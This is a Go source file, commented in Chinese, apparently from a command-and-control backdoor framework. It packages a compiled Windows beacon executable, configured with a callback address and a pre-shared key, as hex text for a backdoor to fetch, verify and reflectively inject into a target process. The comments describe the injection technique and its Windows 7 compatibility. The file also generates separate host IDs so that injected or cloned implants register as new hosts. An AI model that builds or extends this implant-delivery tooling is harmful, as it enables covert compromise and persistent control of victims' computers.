package main

// Windows 注入载荷生成（注入 0xB4 / 克隆 0xA3 的产物；支持 amd64 与 386）。
//
// 链路：监听器把 beacon 源码树编译成 windows/amd64 或 windows/386 可执行文件（配置经 overlay
// 注入：数据面回连地址、PSK、本次构建独立的主机标识），再把**整份 PE 映像**以
// hex 文本作为载荷，经 push_grants 推到文件节点。
//
// 后门执行 0xB4/0xA3 时按任务内容里的一次性凭据取回这份 hex、校验 sha256、
// 解码成 PE 字节后**反射加载**进目标进程（VirtualAllocEx + 基址重定位 + 导入表
// 修复 + 从入口点起线程，见配套后门的 reflectload_windows.go）。与 donut 的
// RunPE（NtCreateSection + PAGE_EXECUTE_WRITECOPY）相比，这条路在 Windows 7
// （含 RTM）上可用；字节流不经过 master。
//
// 载荷格式与后门侧约定：hex 文本 → 解码后以 "MZ" 开头即按 PE 反射加载；不是 PE
// 的旧格式（donut shellcode）后门仍按兼容路径处理。

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"time"
)

// shellcodeArtifact 是一次注入载荷生成的产物（hex 文本，只驻留内存）。
type shellcodeArtifact struct {
	// filename 是展示文件名（.hex）。
	filename string
	// data 是 hex 文本形态的 PE 字节。
	data []byte
	// sha256 是 hex 文本的 sha256（hex）；后门取件后按它校验。
	sha256 string
	// sizeBytes 是 hex 文本的字节数（= 文件节点上对象的大小）。
	sizeBytes int64
}

// buildWindowsShellcode 把已编译的 windows 可执行文件（amd64 或 386）转换成注入载荷。
//
// 产物是 PE 映像的 hex 文本（小写）：0xB4/0xA3 任务内容里的 sha256 也是按这份
// 文本计算的；后门在解码成二进制之前先校验摘要，避免注入被篡改/截断的载荷。
func buildWindowsShellcode(exePath string) (*shellcodeArtifact, error) {
	raw, err := os.ReadFile(exePath)
	if err != nil {
		return nil, fmt.Errorf("读取编译产物失败：%w", err)
	}
	if len(raw) == 0 {
		return nil, fmt.Errorf("编译产物为空")
	}
	if len(raw) < 2 || raw[0] != 'M' || raw[1] != 'Z' {
		return nil, fmt.Errorf("编译产物不是 PE 可执行文件")
	}
	data := []byte(hex.EncodeToString(raw))
	sum := sha256.Sum256(data)
	return &shellcodeArtifact{
		filename:  fmt.Sprintf("windows_shellcode-%d.hex", time.Now().UnixNano()),
		data:      data,
		sha256:    hex.EncodeToString(sum[:]),
		sizeBytes: int64(len(data)),
	}, nil
}

// newInjectedBeaconID 生成本次注入/克隆载荷独立的主机标识。
//
// 被注入的实例与被克隆出来的实例必须能作为**独立主机**上线：若与在跑的后门
// 用同一个 beacon_id，监听器台账里它们是同一台主机（不会新增记录），实例也
// 拿不到自己的任务队列。
func newInjectedBeaconID() (string, error) {
	buf := make([]byte, 16)
	if _, err := rand.Read(buf); err != nil {
		return "", fmt.Errorf("生成载荷主机标识失败：%w", err)
	}
	return hex.EncodeToString(buf), nil
}
